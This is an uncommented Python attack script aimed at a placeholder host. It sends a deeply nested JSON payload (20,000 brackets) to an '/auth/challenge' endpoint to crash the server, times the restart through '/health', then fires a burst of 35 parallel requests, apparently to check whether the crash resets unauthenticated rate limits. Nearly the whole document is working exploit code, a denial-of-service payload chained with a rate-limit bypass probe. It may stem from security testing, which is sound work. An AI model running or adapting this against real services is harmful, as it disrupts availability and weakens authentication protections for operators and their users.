import socket,ssl,time,json,threading
HOST="<HOST>"
CTX=ssl.create_default_context()
def raw_conn(timeout=15):
    s=socket.create_connection((HOST,443),timeout=timeout)
    ss=CTX.wrap_socket(s,server_hostname=HOST)
    ss.settimeout(20)
    return ss
def http(ss,method,path,body,headers=None,read=True):
    h=method+" "+path+" HTTP/1.1\r\nHost: "+HOST+"\r\nConnection: close\r\n"
    hd={"Content-Type":"application/json"}
    if headers: hd.update(headers)
    for k,v in hd.items(): h+=k+": "+v+"\r\n"
    b=body.encode() if isinstance(body,str) else body
    h+="Content-Length: %d\r\n\r\n"%len(b)
    ss.sendall(h.encode()+b)
    buf=b""
    while True:
        try: c=ss.recv(65536)
        except Exception: break
        if not c: break
        buf+=c
    return buf
def health():
    try:
        ss=raw_conn(8); r=http(ss,"GET","/health",""); ss.close()
        line=r.split(b"\r\n",1)[0]; code=int(line.split()[1])
        body=r.split(b"\r\n\r\n",1)[1] if b"\r\n\r\n" in r else b""
        return code,body
    except Exception as e:
        return 0,repr(e).encode()
def challenge(addr):
    try:
        ss=raw_conn(10); r=http(ss,"POST","/auth/challenge",'{"signer":"%s"}'%addr); ss.close()
    except Exception as e:
        return 0,{}
    head=r.split(b"\r\n\r\n",1)[0].decode("latin1")
    code=int(head.split("\r\n",1)[0].split()[1])
    hd={}
    for ln in head.split("\r\n")[1:]:
        k,_,v=ln.partition(":")
        if k.lower().startswith("x-ratelimit"): hd[k.lower()]=v.strip()
    return code,hd
A="<B64>"
print("== pre health",health())
deep="["*20000+"]"*20000
t=time.time()
try:
    ss=raw_conn(10); r=http(ss,"POST","/auth/challenge",deep); ss.close()
    print("crash resp code", r.split(b"\r\n",1)[0], "t=%.2f"%(time.time()-t))
except Exception as e:
    print("crash req exc",repr(e))
# poll health
t0=time.time(); up=None
while time.time()-t0<40:
    code,body=health()
    dt=time.time()-t0
    if code==200:
        try: j=json.loads(body)
        except: j={}
        up=j.get("uptimeSec")
        print("health UP at dt=%.2f uptimeSec=%s"%(dt,up))
        break
    time.sleep(0.4)
else:
    print("still down after 40s")
# immediate burst of 35 parallel
res=[]
lock=threading.Lock()
def one(i):
    c,h=challenge(A)
    with lock: res.append((i,c,h.get("x-ratelimit-remaining-unauth")))
tb=time.time()
ths=[threading.Thread(target=one,args=(i,)) for i in range(35)]
for x in ths: x.start()
for x in ths: x.join()
res.sort()
from collections import Counter
print("burst elapsed %.2f"%(time.time()-tb))
print("codes",Counter(c for _,c,_ in res))
print("sample",res[:4],res[-4:])
